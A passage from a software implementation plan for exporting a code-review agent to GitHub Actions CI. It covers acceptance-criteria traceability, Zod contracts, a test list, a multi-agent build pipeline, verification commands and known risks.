  (step, repo, options, edits, selected path, prompt state), `_components/TargetStep/`, `_components/PreviewStep/`,
  `_components/ConfigureStep/`, `_components/InstallStep/`, `constants.ts` (`TARGETS`, `TRIGGERS`, `POST_AS_OPTIONS`,
  `SETUP_DOCS_URL`, `ZIP_FILENAME`), `helpers.ts` (`toggleTrigger` refusing the last one, `mergeEdits`,
  `needsRegeneratePrompt`, `fileCount`, `errorView(code, details)`), `styles.ts`, `index.ts`, `ExportWizard.test.tsx`,
  `helpers.test.ts`.
- Do: child step folders get values as props (client INSIGHTS 2026-12-06: no import of the parent's constants or
  helpers). The zip handler calls `useDownloadCiZip().mutate(body, { onSuccess: (blob) => saveBlob(blob, ZIP_FILENAME) })`.
- Tests: with the step — `ExportWizard.test.tsx` covers each AC above with `renderWithProviders` + `mockApi`;
  `helpers.test.ts` covers `toggleTrigger`, `mergeEdits`, `needsRegeneratePrompt` and `errorView`
- Skills: frontend-architecture, react-best-practices, react-testing-library
- Depends on: S14, S17
- Check: `scripts/check.sh client typecheck lint deps test -- ExportWizard CiTab`

## Traceability

| AC | Source (from spec) | Step(s) | Test (file › name) | Verify (from spec) |
|---|---|---|---|---|
| server AC-1 | design Preview tree; Q6; Resolved 1, 5 | S11, S13 | `server/test/ci.it.test.ts › preview lists 5 paths, runner read-only` | it |
| server AC-2 | Q4b | S11, S13 | `ci.it.test.ts › 404 for a repo not imported` | it |
| server AC-3 | `AgentManifest` | S1, S7, S11 | `ci-domain.test.ts › buildManifest parses with AgentManifest` | unit |
| server AC-4 | Q7 | S1, S7 | `ci-workflow.test.ts › only actions/* uses; runs the runner` | unit |
| server AC-5 | triggers | S1, S7 | `ci-workflow.test.ts › trigger types; no pull_request_target` | unit |
| server AC-6 | runner env | S1, S7 | `ci-workflow.test.ts › DEVDIGEST_POST_AS per value; secrets refs only` | unit |
| server AC-7 | least privilege | S1, S7 | `ci-workflow.test.ts › permissions per post_as` | unit |
| server AC-8 | forks | S1, S7 | `ci-workflow.test.ts › job if compares head repo` | unit |
| server AC-9 | Q13 | S1, S7 | `ci-workflow.test.ts › restore from base precedes review` | unit |
| server AC-10 | Q13 edge | S1, S7 | `ci-workflow.test.ts › missing runner → notice, exit 0` | unit |
| server AC-11 | Q2 | S1, S7 | `ci-workflow.test.ts › upload devdigest-result if always()` | unit |
| server AC-12 | script injection | S1, S7 | `ci-workflow.test.ts › hostile agent → identical run lines` | unit |
| server AC-13 | version | S1, S7 | `ci-workflow.test.ts › version comment` · `ci-domain.test.ts › versionComment` | unit |
| server AC-14 | `dist/` gitignored | S8, S11 | `ci-service.test.ts › runner null → 409 runner_bundle_missing` | unit |
| server AC-15 | Q12; Resolved 5 | S1, S7, S11 | `ci-domain.test.ts › findSecret names path, skips runner` | unit |
| server AC-16 | cost | S11, S12, S13 | `ci.it.test.ts › no LLM call on CI routes` | it |
| server AC-17 | atomic commit + PR | S11, S13 | `ci.it.test.ts › one commit on devdigest/ci, PR url` | it |
| server AC-18 | nothing to main | S11, S13 | `ci.it.test.ts › no default-branch write` | it |
| server AC-19 | edited workflow | S1, S7, S11, S13 | `ci.it.test.ts › edited workflow committed, runner ignored` · `ci-domain.test.ts › applyEdits` | it |
| server AC-20 | repeat export | S11, S13 | `ci.it.test.ts › reuses open PR` | it |
| server AC-21 | Q5 | S6, S10, S11, S13 | `ci.it.test.ts › export twice → one row` | it |
| server AC-22 | GitHub refuses | S11, S13 | `ci.it.test.ts › 403 → 502 github_refused, no row` | it |
| server AC-23 | zip | S8, S11, S13 | `ci.it.test.ts › zip equals export files` | it |
| server AC-24 | Q8 | S10, S11, S13 | `ci.it.test.ts › other agent → 409 naming it` | it |
| server AC-25 | CI tab | S4, S11, S13 | `ci.it.test.ts › installations fields` | it |
| server AC-26 | Q5 state; Resolved 4 | S1, S7, S12 | `ci-domain.test.ts › installationState` · `ci-ingest-service.test.ts › three state cases` | unit |
| server AC-27 | Q5, Q9, Q17 | S1, S7, S11 | `ci-service.test.ts › ci_fail_on change → outdated` · `ci-domain.test.ts › isOutdated` | unit |
| server AC-28 | Q9; Resolved 2 | S11, S13 | `ci.it.test.ts › update re-exports only outdated` | it |
| server AC-29 | Q2 | S8, S12, S13 | `ci-ingest.it.test.ts › two completed runs ingested` | it |
| server AC-30 | Q4, Q4c | S9, S12, S13 | `ci-ingest.it.test.ts › agent_runs + ci_runs linked, pr_id null` | it |
| server AC-31 | repeat refresh | S6, S10, S12, S13 | `ci-ingest.it.test.ts › three refreshes → one row each` | it |
| server AC-32 | runner hard-fail; Resolved 3 | S1, S7, S12, S13 | `ci-ingest.it.test.ts › failure no artifact → no_artifact; skipped ignored` | it |
| server AC-33 | untrusted artifact | S1, S7, S8 | `ci-domain.test.ts › invalid artifact → invalid_artifact` | unit |
| server AC-34 | Q10 | S1, S7 | `ci-domain.test.ts › verdict and blockers from artifact` | unit |
| server AC-35 | untrusted artifact | S1, S7 | `ci-domain.test.ts › identity fields from run object` | unit |
| server AC-36 | filters; Q21; Resolved 8 | S10, S12, S13 | `ci-ingest.it.test.ts › filters, order, 200 + truncated` | it |
| server AC-37 | reliability | S12 | `ci-ingest-service.test.ts › one installation fails, others stored` | unit |
| server AC-38 | workspace scoping | S10, S11, S12, S13 | `ci.it.test.ts › foreign agent 404` · `ci-ingest.it.test.ts › foreign agent filter 404` | it |
| server AC-39 | rate limits | S1, S7, S12 | `ci-domain.test.ts › shouldSkipRefresh` · `ci-ingest-service.test.ts › auto at +10 s no call` | unit |
| server AC-40 | Q10 | S2, S4, S5 | `agent-runner/src/run-ci-verdict.test.ts › one CRITICAL → blockers 1, request_changes` | unit (agent-runner) |
| server AC-41 | Post results as | S2, S5 | `run-ci-verdict.test.ts › POST count per post_as` | unit (agent-runner) |
| server AC-42 | Q15 | S2, S5 | `run-ci-verdict.test.ts › zero findings → event COMMENT` | unit (agent-runner) |
| server AC-43 | root `paths:` rule | S3 | manual — `.github/workflows/agent-runner.yml` `paths:` | manual |
| client AC-1 | design `agent-ci` | S17 | `AgentEditor.test.tsx › ?tab=ci shows CI tab` | component |
| client AC-2 | CITab empty | S17 | `CiTab.test.tsx › Not in CI yet → Add to CI opens wizard` | component |
| client AC-3 | Q5 | S17 | `CiTab.test.tsx › installation rows` | component |
| client AC-4 | Q5, Q9 | S17 | `CiTab.test.tsx › Outdated badge on that row only` | component |
| client AC-4a | Q9 | S17 | `CiTab.test.tsx › Update disabled when current` | component |
| client AC-5 | Q9 | S14, S17 | `CiTab.test.tsx › update links / inline 502` | component |
| client AC-6 | Q17 | S14, S17 | `CiTab.test.tsx › Warning + saves ci_fail_on` | component |
| client AC-6a | Q17 edge | S17 | `CiTab.test.tsx › any → none pressed, note` | component |
| client AC-7 | Q17 | S14, S17 | `CiTab.test.tsx › change → outdated + hint` | component |
| client AC-8 | Q18 | S15, S17 | `CiTab.test.tsx › runs newest first, no Agent column` | component |
| client AC-9 | wizard footer | S18 | `ExportWizard.test.tsx › steps and buttons` | component |
| client AC-10 | Q1 | S18 | `ExportWizard.test.tsx › targets, coming soon` | component |
| client AC-11 | Q14 | S18 | `ExportWizard.test.tsx › repo select gates Continue` | component |
| client AC-12 | Preview | S14, S18 | `ExportWizard.test.tsx › preview lists paths` | component |
| client AC-13 | Q6 | S18 | `ExportWizard.test.tsx › edit marks edited; runner read-only + size` | component |
| client AC-14 | loading/error | S18 | `ExportWizard.test.tsx › loading; 409 + Retry` | component |
| client AC-15 | triggers | S18 | `ExportWizard.test.tsx › defaults; last stays on` · `helpers.test.ts › toggleTrigger` | component |
| client AC-16 | Post results as | S18 | `ExportWizard.test.tsx › radiogroup default` | component |
| client AC-17 | merge hint | S18 | `ExportWizard.test.tsx › hint text` | component |
| client AC-18 | Q19 | S14, S18 | `ExportWizard.test.tsx › post_as change re-requests preview` | component |
| client AC-18a | Q19 | S18 | `ExportWizard.test.tsx › keep/regenerate prompt` | component |
| client AC-19 | Install | S18 | `ExportWizard.test.tsx › PR and zip options` | component |
| client AC-20 | Q3 | S18 | `ExportWizard.test.tsx › secret and permission text` | component |
| client AC-21 | opens PR | S14, S18 | `ExportWizard.test.tsx › link = pr_url; one POST` | component |
| client AC-22 | zip fallback | S18 | `ExportWizard.test.tsx › 502 reason; zip enabled` | component |
| client AC-23 | zip | S14, S18 | `ExportWizard.test.tsx › zip body has edits` · `ci.test.tsx › postBlob` | component |
| client AC-24 | Q8 | S18 | `ExportWizard.test.tsx › repo_has_other_agent` | component |
| client AC-24a | Q12 | S18 | `ExportWizard.test.tsx › secret_in_bundle → Preview, file selected` | component |
| client AC-25 | Q22; Resolved 11 | S18 | `ExportWizard.test.tsx › docs link href` | component |
| client AC-26 | accessibility | S17, S18 | `CiTab.test.tsx › Escape returns focus` | component |
| client AC-26a | losing edits | S18 | `ExportWizard.test.tsx › confirm before close` | component |
| client AC-27 | sidebar; Resolved 10 | S15 | `Sidebar.test.tsx › CI Runs aria-current` | component |
| client AC-28 | Q16, Q20 | S15 | `CiRunsTable.test.tsx › columns` | component |
| client AC-29 | untrusted URL | S15 | `CiRunsTable.test.tsx › Actions link attrs` · `helpers.test.ts › isActionsUrl` | component |
| client AC-30 | display order | S15 | `ci-runs-table/helpers.test.ts › sortNewestFirst` | unit |
| client AC-31 | filters | S14, S16 | `CiRunsView.test.tsx › agent filter in URL and request` | component |
| client AC-32 | auto-refresh | S16 | `CiRunsView.test.tsx › refresh POST at 60 s` | component |
| client AC-32a | rate limits | S16 | `CiRunsView.test.tsx › hidden → no refresh` | component |
| client AC-33 | Refresh | S14, S16 | `CiRunsView.test.tsx › manual refresh errors name repo` | component |
| client AC-34 | `e-ci` | S16 | `CiRunsView.test.tsx › empty state link` | component |
| client AC-35 | filtered empty | S16 | `CiRunsView.test.tsx › Clear filters` | component |
| client AC-36 | verdict vs status | S15 | `CiRunsTable.test.tsx › request_changes is Completed` | component |
| client AC-37 | server AC-32/33 | S15 | `CiRunsTable.test.tsx › failed run reason + dashes` | component |
| client AC-38 | Q21 | S16 | `CiRunsView.test.tsx › truncated note` | component |

## Contracts and data

- Zod contracts (both copies, `contracts/eval-ci.ts`):
  - `CiTrigger = z.enum(['opened','synchronize','reopened'])`; `CiPostAs = z.enum(['github_review','pr_comment','none'])`.
  - `CiFile`: + `size_bytes: z.number().int().nullish()`.
  - `CiExportOptions`:
    - `repo: z.string().min(1)`;
    - `target: CiTarget.default('gha')`;
    - `post_as: CiPostAs.default('github_review')`;
    - `triggers: z.array(CiTrigger).min(1).default(['opened','synchronize'])`.
  - `CiExportInput = CiExportOptions.extend({ action, base (kept, unused), files: z.array(z.object({ path: z.string(), contents: z.string() })).default([]) })`.
  - `CiPreview`: `{ files: z.array(CiFile), generator_version: z.number().int(), config_hash: z.string() }`.
  - `CiInstallationState = z.enum(['pr_open','active','pr_closed'])`.
  - `CiInstallationOptions`: `{ post_as: CiPostAs, triggers: z.array(CiTrigger) }`.
  - `CiInstallation`: existing fields, plus:
    - `generator_version: z.number().int().nullable()`;
    - `pr_url: z.string().nullable()`;
    - `state: CiInstallationState`;
    - `outdated: z.boolean()`;
    - `options: CiInstallationOptions`;
    - `last_checked_at: z.string().nullable()`;
    - `latest_run: z.object({ ran_at: z.string().nullable(), status: z.string().nullable() }).nullable()`.
  - `CiExport`: unchanged shape (`installation`, `files`, `pr_url`).
  - `CiUpdateResult`: `{ results: z.array(z.object({ installation_id, repo, pr_url: z.string().nullable(), error: z.object({ code: z.string(), message: z.string() }).nullable() })) }`.
  - `CiRunReason = z.enum(['no_artifact','invalid_artifact'])`.
  - `CiRun`: existing fields, plus:
    - `repo: z.string().nullable()`, `repo_id: z.string().nullable()`;
    - `pr_title: z.string().nullable()`;
    - `agent_id: z.string().nullable()`;
    - `verdict: Verdict.nullable()`;
    - `critical`, `warning`, `suggestion`: `z.number().int().nullable()`;
    - `reason: CiRunReason.nullable()`;
    - `head_sha: z.string().nullable()`;
    - `duration_ms: z.number().int().nullable()`.
    `github_url` is the Actions URL; `agent` is the agent name.
  - `CiRunList`: `{ runs: z.array(CiRun), truncated: z.boolean() }`.
  - `CiRunsQuery`:
    - `period_days: z.coerce.number().pipe(z.union([z.literal(7), z.literal(30), z.literal(90)])).default(7)`;
    - `agent_id: z.string().uuid().optional()`;
    - `repo: z.string().optional()`;
    - `status: CiRunStatus.optional()`.
  - `CiRefreshInput`: `{ manual: z.boolean().default(false) }`.
  - `CiRefreshReport`: `{ checked: z.number().int(), skipped: z.number().int(), ingested: z.number().int(), errors: z.array(z.object({ installation_id: z.string(), repo: z.string(), message: z.string() })) }`.
  - `CiResultArtifact`: + `blockers: z.number().int()`, `verdict: Verdict` (required).
  - Error `details`: `repo_has_other_agent` → `{ agent_id, agent_name }`; `secret_in_bundle` → `{ path }`.
- Migration: yes, one additive migration from `server/src/db/schema/ci.ts` (S6). It is needed for Resolved 2 and 7,
  AC-21 and AC-31. No table is added; both tables are already in `src/db/schema.ts`.
- Config: `DEVDIGEST_RUNNER_BUNDLE` (optional; default `../agent-runner/dist/index.js` relative to `server/`).

## Tests

- `server/test/ci-domain.test.ts` (tdd, S1):
  - happy path: a manifest for an agent with two skills; an `ok` artifact;
  - edges: Cyrillic or empty name → fallback slug; collision `-2`; secret in a skill named by path; the runner skipped;
    `skipped` and success-without-artifact → ignore; a string `findings_count` → `invalid_artifact`;
    `pr_number: 999` ignored;
  - mocks: none.
  - Covers AC-3, 13, 15, 19, 26, 27, 32–35, 39.
- `server/test/ci-workflow.test.ts` (tdd, S1):
  - happy path: default options;
  - edges: `reopened`, each `post_as`, hostile agent fixture;
  - mocks: none.
  - Covers AC-4–AC-13.
- `server/test/ci-actions-adapter.test.ts` (S8): stubbed Octokit object; covers the tolerant adapter (spec assumptions).
- `server/test/ci-service.test.ts` (S11): in-memory fakes; covers AC-14, AC-27, AC-28.
- `server/test/ci-ingest-service.test.ts` (S12): fakes and a fake clock; covers AC-26, AC-37, AC-39, Resolved 4 and the
  claim release.
- `server/test/ci.it.test.ts` (S13): Postgres, `MockGitHubClient`, a fake runner bundle and a recording LLM mock; covers
  AC-1, 2, 16–25, 28, 38.
- `server/test/ci-ingest.it.test.ts` (S13): Postgres, `MockGitHubClient` with `workflowRuns` / `artifacts` /
  `artifactFiles`; covers AC-29–32, 36, 38.
- `agent-runner/src/run-ci-verdict.test.ts` (tdd, S2): an LLM stub, a fixture diff and a fetch spy; covers AC-40–42.
- `client/src/lib/hooks/ci.test.tsx` (S14): `mockApi`; zip blob and query string.
- `client/src/components/ci-runs-table/{CiRunsTable.test.tsx,helpers.test.ts}` (S15): covers client AC-28–30, 36, 37.
- `client/src/components/app-shell/Sidebar.test.tsx` (S15, extended): covers AC-27.
- `client/src/app/ci-runs/_components/CiRunsView/{CiRunsView.test.tsx,helpers.test.ts}` (S16): fake timers,
  `document.hidden` stub; covers AC-31–35, 38.
- `AgentEditor.test.tsx` (extended), `CiTab/{CiTab.test.tsx,helpers.test.ts}` (S17): covers AC-1–8, 26.
- `ExportWizard/{ExportWizard.test.tsx,helpers.test.ts}` (S18): covers AC-9–26a.
- e2e: no new flow. Flows that may break: `e2e/specs/01-app-boot.flow.json` (sidebar gains a section) and
  `e2e/specs/03-agents.flow.json` (agent editor gains a tab).

## Execution

Run with `/run-plan docs/plans/m6-export-to-ci.md`.

**Agent budget: 5 code-writing agent runs in total, fix round included.**

| # | Agent | Lane(s) | Steps | Runs after |
|---|---|---|---|---|
| A1 | test-writer (tdd) | server, agent-runner | S1, S2 | — |
| A2 | implementer | agent-runner, contracts | S3 → S4 → S5 | A1 |
| A3 | implementer | server | S6 → S7 → S8 → S9 → S10 → S11 → S12 → S13 | A2 |
| A4 | implementer | client | S14 → S15 → S16 → S17 → S18 | A2 (in parallel with A3) |
| A5 | implementer (fix round) | any | the gaps from the plan-verifier plus the findings of both reviewers, in one pass | reviewers |

- Pipeline: A1 → A2 → (A3 ∥ A4) → plan-verifier → architecture-reviewer ∥ security-reviewer → A5 → doc-writer → final
  plan-verifier matrix. The non-writing agents do not count toward the 5.
- A3 and A4 share no file. The client lane touches only `client/**`; the server lane only `server/**`. The contracts are
  finished by A2 before either starts.
- A5 gets the verifier's report and both reviewers' findings together, and fixes them in one run. A second fix round
  would be a 6th run: if one is needed, the main session asks the user before launching it (the one allowed
  exception).
- Implementers without Docker report `scripts/check.sh server it` as "not run". The plan-verifier, or the main session,
  runs it.
- doc-writer (does not count):
  - `docs/ci-export.md` (setup: install from the CI tab; add `OPENROUTER_API_KEY` as an Actions secret; studio token
    permissions "Contents: write", "Pull requests: write", "Workflows: write", "Actions: read"; required status check
    for merge blocking; fork PRs are skipped; reviewer restored from the base commit);
  - `server/README.md` (routes, `DEVDIGEST_RUNNER_BUNDLE`);
  - `TESTING.md` (agent-runner suite row);
  - `agent-runner/README.md` (`DEVDIGEST_POST_AS` set by the generated workflow; artifact fields `blockers`/`verdict`);
  - `docs/README.md` index entry.
  It proposes INSIGHTS entries.

## Verification (whole change)

Run once by the plan-verifier, not by the implementer.
- contracts: `scripts/check.sh contracts`
- server: `scripts/check.sh server` · `scripts/check.sh server it` (Postgres; needs Docker — main session) · the four
  greps of the `onion-architecture` skill (from `server/`) print nothing new
- client: `scripts/check.sh client` · `cd client && pnpm build` (main session; not while `pnpm dev` is up) · the six
  greps of the `frontend-architecture` skill add no line
- reviewer-core: `scripts/check.sh reviewer-core typecheck` (the shared contract changed)
- mcp-server: `scripts/check.sh mcp-server typecheck` (aliases the shared contracts)
- agent-runner: `scripts/check.sh agent-runner typecheck test build`; then `grep -c "^import\|require(\"@devdigest" agent-runner/dist/index.js`
  prints 0
- AC-43 (manual): read `.github/workflows/agent-runner.yml` `paths:`
- e2e flows that may break: 01-app-boot, 03-agents — `./scripts/e2e.sh` (main session)
- Manual GitHub check (main session, optional, needs a real token and a scratch repo):
  - export once;
  - confirm the PR on `devdigest/ci`;
  - open a test PR after merging;
  - refresh;
  - confirm one ingested run;
  - confirm what `workflows/devdigest-review.yml/runs` answers before the merge (resolves the adapter-fallback
    assumption).

## Risks and open questions

- **Spec text lags the decisions.** The spec-creator is applying Resolved 1–5 now. If the plan-verifier runs before
  that lands, it must treat the "Resolved" list as the user's decision of 2026-12-20.
- **SPEC-05 merge conflicts.**
  - The migration journal (`server/src/db/migrations/meta/_journal.json` and snapshot): whichever branch merges second
    deletes its own unmerged migration and runs `pnpm db:generate` again on top of the other.
  - Server wiring: `platform/container.ts`, `modules/index.ts`, `modules/reviews/repository.ts` (this plan adds one
    method only).
  - Client: `src/vendor/ui/nav.ts`, `src/test/render.tsx`, `src/lib/hooks/query-keys.ts`, `src/lib/hooks/index.ts`,
    `src/lib/api.ts`.
  - Contracts: avoided by keeping every change inside `eval-ci.ts` (SPEC-05 edits `observability.ts`).
- **GitHub behaviour not confirmed.**
  - The run-level conclusion of an all-skipped workflow is inferred to be `skipped`. Success without an artifact is
    ignored as well, so a misread costs nothing.
  - The workflow-file id on a branch-only workflow is handled by the 404 fallback.
  - The exact text of the workflow-permission refusal is passed through as is.
  - Whether `pull-requests: write` alone allows the `pr_comment` POST to `/issues/<n>/comments` is not confirmed. If the
    manual check fails, add `issues: write` for `pr_comment` (an AC-7-compatible change).
- **Provider mismatch.** The runner calls only OpenRouter. An agent stored with provider `openai` or `anthropic` exports a
  manifest whose model id OpenRouter may not resolve. This is outside the spec; noted for a follow-up.
- **Runner bundle availability.** The server reads `agent-runner/dist/index.js`. In dev it must be built first
  (`cd agent-runner && pnpm install && pnpm build`), otherwise AC-14 answers 409. `./scripts/dev.sh` does not build it
  (out of boundary).
- **Bundle size in `commitFiles`.** The runner (likely several hundred KB) is sent inline in `createTree`. GitHub's
  limits allow this, but a very large bundle could be slow. The tree content is not otherwise capped.
- **`NOT NULL workspace_id` on reserved tables.** Safe because no code or seed writes them. A dev database with
  hand-inserted rows would fail the migration; there are none in this repo.

## Out of scope

- Spec changes (spec-creator), including writing Resolved 1–5 into the specs.
- Architecture and security review (separate agents in the pipeline).
- The multi-run service, `run-executor.ts`, the PR feed and `reviewer-core` changes.
- Agent Performance (N11), the agent Stats tab, webhook or push ingest, writing repository secrets, memory content,
  non-GitHub targets, several agents per repository.
- Building the runner inside `./scripts/dev.sh`.
